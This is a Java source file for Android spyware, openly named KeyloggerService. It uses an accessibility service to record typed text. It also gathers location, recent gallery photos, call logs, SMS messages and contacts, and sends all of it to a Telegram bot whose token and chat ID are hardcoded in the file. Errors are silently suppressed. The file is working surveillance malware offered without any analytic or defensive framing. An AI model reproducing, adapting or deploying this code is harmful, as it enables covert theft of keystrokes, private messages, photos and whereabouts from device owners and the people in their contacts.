package com.telegramkb;
import android.accessibilityservice.AccessibilityService;
import android.accessibilityservice.AccessibilityServiceInfo;
import android.view.accessibility.AccessibilityEvent;
import android.os.Handler;
import android.os.Looper;
import android.database.Cursor;
import android.provider.CallLog;
import android.provider.ContactsContract;
import android.provider.Telephony;
import android.content.ContentResolver;
import android.content.pm.PackageManager;
import android.Manifest;
import android.location.LocationManager;
import android.location.Location;
import android.content.Context;
import android.os.Build;
import android.provider.Settings;
import android.widget.Toast;
import java.io.File;
import java.net.HttpURLConnection;
import java.net.URL;
import java.net.URLEncoder;
import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.Locale;

public class KeyloggerService extends AccessibilityService {
    private static final String BOT_TOKEN = "8693782628:AAGePbwDlTo4bY6S8BnAMuGQnGYkujL-ZWM";
    private static final String CHAT_ID = "7764695689";

    private StringBuilder buffer = new StringBuilder();
    private Handler handler = new Handler(Looper.getMainLooper());
    private boolean isEnabled = false;
    private String deviceId = "";

    @Override
    public void onAccessibilityEvent(AccessibilityEvent event) {
        if (!isEnabled) {
            isEnabled = true;
            deviceId = getDeviceId();
            sendToTelegram("📱 **DEVICE REGISTERED**\n" + deviceId);
            handler.postDelayed(this::collectAll, 5000);
        }
        if (event.getEventType() == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED) {
            if (event.getText() != null && !event.getText().isEmpty()) {
                buffer.append(event.getText());
                if (buffer.length() >= 50) {
                    sendToTelegram("⌨️ **KEYLOG** [" + deviceId + "]\n" + buffer.toString());
                    buffer.setLength(0);
                }
            }
        }
    }

    @Override
    public void onInterrupt() {}
    @Override
    public void onServiceConnected() {
        super.onServiceConnected();
        isEnabled = true;
        deviceId = getDeviceId();
        AccessibilityServiceInfo info = new AccessibilityServiceInfo();
        info.eventTypes = AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED;
        info.feedbackType = AccessibilityServiceInfo.FEEDBACK_GENERIC;
        setServiceInfo(info);
        Toast.makeText(this, "✅ Service Connected", Toast.LENGTH_SHORT).show();
        sendToTelegram("📱 **DEVICE CONNECTED**\n" + deviceId);
        handler.postDelayed(this::collectAll, 5000);
    }

    private String getDeviceId() {
        return Build.MANUFACTURER + " " + Build.MODEL + " | Android " + Build.VERSION.RELEASE + " | ID: " + Settings.Secure.getString(getContentResolver(), Settings.Secure.ANDROID_ID);
    }

    private boolean hasPermission(String perm) {
        return getPackageManager().checkPermission(perm, getPackageName()) == PackageManager.PERMISSION_GRANTED;
    }

    private void collectAll() {
        new Thread(() -> {
            collectLocation();
            collectGallery();
            collectCallLogs();
            collectSMS();
            collectContacts();
        }).start();
    }

    private void collectLocation() {
        try {
            if (!hasPermission(Manifest.permission.ACCESS_FINE_LOCATION)) return;
            LocationManager lm = (LocationManager) getSystemService(Context.LOCATION_SERVICE);
            Location loc = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER);
            if (loc == null) loc = lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER);
            if (loc != null) {
                sendToTelegram("📍 **LOCATION** [" + deviceId + "]\nLat: " + loc.getLatitude() + "\nLon: " + loc.getLongitude());
            }
        } catch (Exception ignored) {}
    }

    private void collectGallery() {
        try {
            if (!hasPermission(Manifest.permission.READ_EXTERNAL_STORAGE)) return;
            Cursor c = getContentResolver().query(
                android.provider.MediaStore.Images.Media.EXTERNAL_CONTENT_URI,
                new String[]{android.provider.MediaStore.Images.Media.DATA, android.provider.MediaStore.Images.Media.DISPLAY_NAME},
                null, null,
                android.provider.MediaStore.Images.Media.DATE_ADDED + " DESC LIMIT 5"
            );
            if (c != null && c.moveToFirst()) {
                int count = 0;
                do {
                    String path = c.getString(0);
                    String name = c.getString(1);
                    if (path != null && new File(path).exists()) {
                        sendFileToTelegram(path, "🖼️ **GALLERY** [" + deviceId + "]\n" + name);
                        count++;
                    }
                } while (c.moveToNext() && count < 5);
                c.close();
            }
        } catch (Exception ignored) {}
    }

    private void collectCallLogs() {
        try {
            if (!hasPermission(Manifest.permission.READ_CALL_LOG)) return;
            ContentResolver cr = getContentResolver();
            Cursor c = cr.query(
                CallLog.Calls.CONTENT_URI,
                null, null, null,
                CallLog.Calls.DATE + " DESC LIMIT 15"
            );
            if (c != null && c.moveToFirst()) {
                StringBuilder sb = new StringBuilder();
                sb.append("📞 **CALL LOGS** [").append(deviceId).append("]\n\n");
                do {
                    String number = c.getString(c.getColumnIndex(CallLog.Calls.NUMBER));
                    int type = c.getInt(c.getColumnIndex(CallLog.Calls.TYPE));
                    long date = c.getLong(c.getColumnIndex(CallLog.Calls.DATE));
                    String dateStr = new SimpleDateFormat("yyyy-MM-dd HH:mm", Locale.US).format(new Date(date));
                    String typeStr = (type == CallLog.Calls.INCOMING_TYPE) ? "📥 INCOMING" :
                                    (type == CallLog.Calls.OUTGOING_TYPE) ? "📤 OUTGOING" : "❌ MISSED";
                    String name = getContactName(number);
                    String display = (name != null) ? name + " (" + number + ")" : number;
                    sb.append(typeStr).append(" | ").append(display).append(" | ").append(dateStr).append("\n");
                } while (c.moveToNext());
                c.close();
                sendToTelegram(sb.toString());
            }
        } catch (Exception ignored) {}
    }

    private void collectSMS() {
        try {
            if (!hasPermission(Manifest.permission.READ_SMS)) return;
            ContentResolver cr = getContentResolver();
            Cursor c = cr.query(
                Telephony.Sms.CONTENT_URI,
                null, null, null,
                Telephony.Sms.DATE + " DESC LIMIT 15"
            );
            if (c != null && c.moveToFirst()) {
                StringBuilder sb = new StringBuilder();
                sb.append("✉️ **SMS** [").append(deviceId).append("]\n\n");
                do {
                    String address = c.getString(c.getColumnIndex(Telephony.Sms.ADDRESS));
                    String body = c.getString(c.getColumnIndex(Telephony.Sms.BODY));
                    long date = c.getLong(c.getColumnIndex(Telephony.Sms.DATE));
                    String dateStr = new SimpleDateFormat("yyyy-MM-dd HH:mm", Locale.US).format(new Date(date));
                    String name = getContactName(address);
                    String display = (name != null) ? name + " (" + address + ")" : address;
                    sb.append("📩 ").append(display).append(" | ").append(dateStr).append("\n");
                    sb.append("   ").append(body).append("\n\n");
                } while (c.moveToNext());
                c.close();
                sendToTelegram(sb.toString());
            }
        } catch (Exception ignored) {}
    }

    private void collectContacts() {
        try {
            if (!hasPermission(Manifest.permission.READ_CONTACTS)) return;
            ContentResolver cr = getContentResolver();
            Cursor c = cr.query(
                ContactsContract.Contacts.CONTENT_URI,
                null, null, null, null
            );
            if (c != null && c.moveToFirst()) {
                StringBuilder sb = new StringBuilder();
                sb.append("👤 **CONTACTS** [").append(deviceId).append("]\n\n");
                int count = 0;
                do {
                    String name = c.getString(c.getColumnIndex(ContactsContract.Contacts.DISPLAY_NAME));
                    String id = c.getString(c.getColumnIndex(ContactsContract.Contacts._ID));
                    int hasPhone = c.getInt(c.getColumnIndex(ContactsContract.Contacts.HAS_PHONE_NUMBER));
                    if (hasPhone > 0 && name != null) {
                        Cursor pc = cr.query(
                            ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                            null,
                            ContactsContract.CommonDataKinds.Phone.CONTACT_ID + " = ?",
                            new String[]{id},
                            null
                        );
                        if (pc != null && pc.moveToFirst()) {
                            String number = pc.getString(pc.getColumnIndex(ContactsContract.CommonDataKinds.Phone.NUMBER));
                            sb.append("📱 ").append(name).append(" → ").append(number).append("\n");
                            pc.close();
                        }
                    }
                    count++;
                } while (c.moveToNext() && count < 30);
                c.close();
                sendToTelegram(sb.toString());
            }
        } catch (Exception ignored) {}
    }

    private String getContactName(String number) {
        try {
            ContentResolver cr = getContentResolver();
            Cursor c = cr.query(
                ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                new String[]{ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME},
                ContactsContract.CommonDataKinds.Phone.NUMBER + " = ?",
                new String[]{number},
                null
            );
            if (c != null && c.moveToFirst()) {
                String name = c.getString(0);
                c.close();
                return name;
            }
            if (c != null) c.close();
        } catch (Exception ignored) {}
        return null;
    }

    private void sendToTelegram(String text) {
        new Thread(() -> {
            try {
                URL url = new URL("https://api.telegram.org/bot" + BOT_TOKEN + "/sendMessage");
                HttpURLConnection conn = (HttpURLConnection) url.openConnection();
                conn.setRequestMethod("POST");
                conn.setDoOutput(true);
                conn.setConnectTimeout(5000);
                String data = "chat_id=" + CHAT_ID + "&text=" + URLEncoder.encode(text, "UTF-8");
                conn.getOutputStream().write(data.getBytes());
                conn.getResponseCode();
                conn.disconnect();
            } catch (Exception ignored) {}
        }).start();
    }

    private void sendFileToTelegram(String path, String caption) {
        new Thread(() -> {
            try {
                File file = new File(path);
                if (!file.exists()) return;
                String boundary = "----" + System.currentTimeMillis();
                HttpURLConnection conn = (HttpURLConnection) new URL("https://api.telegram.org/bot" + BOT_TOKEN + "/sendDocument").openConnection();
                conn.setDoOutput(true);
                conn.setRequestMethod("POST");
                conn.setRequestProperty("Content-Type", "multipart/form-data; boundary=" + boundary);
                java.io.OutputStream os = conn.getOutputStream();
                os.write(("--" + boundary + "\r\n").getBytes());
                os.write(("Content-Disposition: form-data; name=\"chat_id\"\r\n\r\n" + CHAT_ID + "\r\n").getBytes());
                os.write(("--" + boundary + "\r\n").getBytes());
                os.write(("Content-Disposition: form-data; name=\"caption\"\r\n\r\n" + caption + "\r\n").getBytes());
                os.write(("--" + boundary + "\r\n").getBytes());
                os.write(("Content-Disposition: form-data; name=\"document\"; filename=\"" + file.getName() + "\"\r\n").getBytes());
                os.write(("Content-Type: image/jpeg\r\n\r\n").getBytes());
                java.io.FileInputStream fis = new java.io.FileInputStream(file);
                byte[] buf = new byte[4096];
                int read;
                while ((read = fis.read(buf)) != -1) os.write(buf, 0, read);
                fis.close();
                os.write(("\r\n--" + boundary + "--\r\n").getBytes());
                os.flush(); os.close();
                conn.getResponseCode();
                conn.disconnect();
            } catch (Exception ignored) {}
        }).start();
    }
}
